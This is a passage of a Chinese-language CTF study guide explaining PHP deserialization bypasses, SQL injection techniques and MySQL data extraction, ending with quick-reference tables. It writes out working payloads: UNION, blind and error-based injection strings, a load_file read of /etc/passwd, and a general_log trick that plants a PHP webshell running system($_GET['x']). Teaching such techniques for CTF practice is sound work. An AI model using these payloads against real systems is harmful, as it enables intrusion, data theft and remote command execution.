> **关键**：你一次都没调用过 `run()`，是 `__destruct` 替你调的。**POP 链 = 可控属性 → 自动方法 → 危险函数**。

---

### 例 5-5：绕过 `__wakeup`（CVE-2016-7124）

```php
class User {
    public $name;
    public function __wakeup() {
        $this->name = 'guest';        // 想把名字改回来
    }
}
```

**正常**：`unserialize` 后 `name` 一定被改成 `guest`。

**绕过**：把**属性个数写大**（写 2，实际只有 1）：
```
O:4:"User":2:{s:4:"name";s:5:"admin";}
```

**效果**：PHP 发现"声明 2 个、实际只有 1 个" → 抛异常/跳过 `__wakeup` → `name` 保持 `admin`。

> **影响版本**：PHP < 5.6.25 / < 7.0.10。老 CTF 题常考。

---

### 例 5-6：私有属性的键名

```php
class User { private $pwd = 'x'; protected $age = 1; }
```

序列化后：
```
O:4:"User":2:{s:9:"%00User%00pwd";s:1:"x";s:6:"%00*%00age";i:1;}
```

**为什么**：private 的键名是 NUL + 类名 + NUL + 属性名，protected 是 NUL + * + NUL + 属性名。PHP 用这个前缀区分可见性。

**要注意**：
- 长度算法：`%00User%00pwd` = NUL(1) + User(4) + NUL(1) + pwd(3) = **9**，所以要写 `s:9:`
- URL 里传要用 `%00`，直接写空字符传不进去
- 长度对不上，`unserialize` 直接失败 —— 手写 payload 最常见的错

> **关键**：格式里每个长度都必须精确，差 1 就整条 payload 失效。

---

## 第 6 章 · SQL 查询与注入（5 题）

> 这一章只为看清一件事：**你输入的东西，最后被拼进了哪句话**。

### 例 6-1：`UNION` + 注释

```php
$sql = "SELECT * FROM news WHERE id=$id";
```

**传**：`?id=1 union select 1,2,3 -- -`

**拼出来**：
```sql
SELECT * FROM news WHERE id=1 union select 1,2,3 -- -
```

**发生什么**：
- `union select 1,2,3` 把第二条查询结果拼到第一条后面
- `-- ` 把后面多余的东西注释掉（`--` 后**必须有空格**，所以写 `-- -`）

> **关键**：所有 payload 结尾 `-- -` `#` `%23`，目的都是**截断后半句**。`union` 的列数必须和原查询一样多。

---

### 例 6-2：用 `ORDER BY` 数有几列

```sql
SELECT * FROM news WHERE id=1 ORDER BY 1   -- 正常
SELECT * FROM news WHERE id=1 ORDER BY 3   -- 正常
SELECT * FROM news WHERE id=1 ORDER BY 4   -- 报错
```

**结论**：报错的那个减 1，就是列数（这里 3 列）。

> **关键**：`union select` 要求列数一致，所以要先数清楚。数错就报错。

---

### 例 6-3：布尔盲注

```php
$sql = "SELECT * FROM news WHERE id=$id";
$r = mysqli_query($conn, $sql);
if (mysqli_num_rows($r) > 0) echo "文章存在"; else echo "文章不存在";
```

**传**：`?id=1 and length(database())>5`

**发生什么**：
- 库名长度 > 5 → "文章存在"
- 长度 ≤ 5 → "文章不存在"

**于是**页面虽然只回两句话，但**每一问都能得到一个"是/否"**：
```
length(database())>5   → 存在    长度>5
length(database())>10  → 不存在  长度≤10
length(database())>7   → 存在    长度>7
... 最后确定长度=8
然后 substr(database(),1,1)='a' → 一位一位猜字符
```

> **关键**：盲注不是"看不到结果就没办法"，而是**把结果变成是/否，一位一位问**。三个零件：`length()` `substr()` `ascii()`。

---

### 例 6-4：报错注入（有报错回显时）

```php
$sql = "SELECT * FROM news WHERE id=$id";
$r = mysqli_query($conn, $sql) or die(mysqli_error($conn));
```

**传**：`?id=1 and extractvalue(1,concat(0x7e,(select database())))`

**发生什么**：`extractvalue` 的第二个参数必须是合法 XPath，传进去的库名让它报错 → 报错信息里**带出了库名** → `die()` 把报错打印到页面。

**页面显示**：
```
XPATH syntax error: '~ctfdb'
```

> **关键**：报错注入的前提是**页面会把 MySQL 报错打印出来**（`or die(mysqli_error())`、`display_errors=On`）。

---

### 例 6-5：字符型必须闭合引号

```php
$sql = "SELECT * FROM users WHERE name='$name'";
```

**传 A**：`?name=admin` → 拼成 `WHERE name='admin'` → 正常。
**传 B**：`?name=admin' -- -` → 拼成 `WHERE name='admin' -- -'` → 后半句被注释 → 正常返回 admin。

**如果是数字型**（`WHERE id=$id`）：不需要引号，`?id=1 union select ...` 直接拼上。

> **关键**：先判断数字型还是字符型 —— 看代码里 `$x` 外面**有没有引号**。有引号就得用 `'` 闭合。

---

## 第 7 章 · MySQL 信息库与权限（4 题）

> 这一章只为回答一个问题：**拿到注入了，怎么把库里的东西掏出来**。

### 例 7-1：`information_schema` 三张表

```sql
-- 1. 有哪些库
select schema_name from information_schema.schemata;

-- 2. 这个库里有哪些表
select table_name from information_schema.tables
where table_schema='ctfdb';

-- 3. 这张表有哪些列
select column_name from information_schema.columns
where table_schema='ctfdb' and table_name='users';
```

**三步走**：库 → 表 → 列 → 最后 `select * from ctfdb.users` 拿数据。

> **关键**：`information_schema` 是**元数据库**，存的是"所有库/表/列的名字"。不用它，你连表叫什么都不知道。

---

### 例 7-2：`load_file` 读服务器文件

```sql
select load_file('/etc/passwd');
```

**前提四个条件**（缺一个都不行）：
1. 当前数据库用户有 **FILE 权限**
2. `secure_file_priv` 允许这个路径
3. 用**绝对路径**
4. 文件**可读**

> **关键**：看到 `load_file` 先问"有没有 FILE 权限"，没有就白搭。

---

### 例 7-3：`secure_file_priv` 决定能不能读写

```sql
select @@secure_file_priv;
```

| 返回值 | 含义 |
|---|---|
| 空字符串 | 任意路径都能读写 |
| 某个目录 `/var/lib/mysql-files/` | 只能读写这个目录 |
| `NULL` | **完全禁止** |

> **关键**：MySQL 5.7+ 默认是 `NULL` 或某个目录，所以现在 `INTO OUTFILE` 比老版本难打得多。

---

### 例 7-4：日志写马

```sql
set global general_log = 'ON';
set global general_log_file = '/var/www/html/shell.php';
select '<?php system($_GET["x"]); ?>';
```

**发生什么**：开启 general log 后，**每一条执行的 SQL 都会被写进日志文件**。日志路径指到 web 目录 → 日志里就带着你写的 PHP 代码 → 访问 `shell.php` 执行。

> **关键**：这是"没有 FILE 权限时的替代路线"。条件：有 `general_log` 修改权限 + 知道 web 绝对路径 + 目录可写。

---

# 第四部分 · 速查

## 看到这个 → 想到这个

| 看到这个 | 立刻想到 |
|---|---|
| `==` + `md5` | `0e` 碰撞 |
| `extract` / `$$k` | 变量覆盖 |
| `!strpos(...)` | 位置 0 是假值 |
| `str_replace` 删关键词 | 双写/大小写 |
| `include` + 变量 | 包含漏洞，能执行 |
| `file_get_contents` + 变量 | 任意文件读，只能看 |
| `$_FILES['name']` | 文件名可控 |
| `unserialize` | 魔术方法自动跑 |
| `-- -` 结尾 | 注释截断 |
| 只有"对/错"两种回显 | 布尔盲注 |

## 七章必背 30 点

| 章 | 必须记住的 |
|---|---|
| 1 | `==` 弱比较、`$_SERVER` 可伪造、`$$k`、`extract` 覆盖、`global` |
| 2 | 单双引号差异、`strlen` 数字节、`strpos` 返回 0、`str_replace` 只扫一遍、`/e`、`/i`、`$` 吃换行 |
| 3 | `include` 执行 vs `file_get_contents` 只读、伪协议、`../` |
| 4 | `$_FILES` 五键、`error=0`、`move_uploaded_file`、黑名单必漏、图片马 |
| 5 | `__wakeup` 自动跑、`__destruct` 回收时跑、`O:4:"User"` 格式、POP 链、`phar://` |
| 6 | 注释 `-- ` 要空格、`UNION` 列数相同、四型注入、`information_schema` |
| 7 | 三张元表、FILE 权限、`secure_file_priv`、四个读写条件 |

## 三格验收法

给一段代码，30 秒内答出：

```
① 输入 = 哪个 $_ 变量
② 去了哪 = echo / SQL / include / 文件 / 命令
③ 过滤 = 有没有 if、有没有转义函数、有没有白名单
```

**三格全对 = 这段代码你看懂了。**

## 只背这 20 个也能开工

```
输入    $_GET $_POST $_COOKIE $_FILES $_SERVER $_REQUEST
字符串  strlen substr strpos str_replace explode implode trim
数组    foreach in_array array_merge count array_keys
文件    include file_get_contents file_put_contents move_uploaded_file
输出    echo var_dump
判断    isset empty intval
```
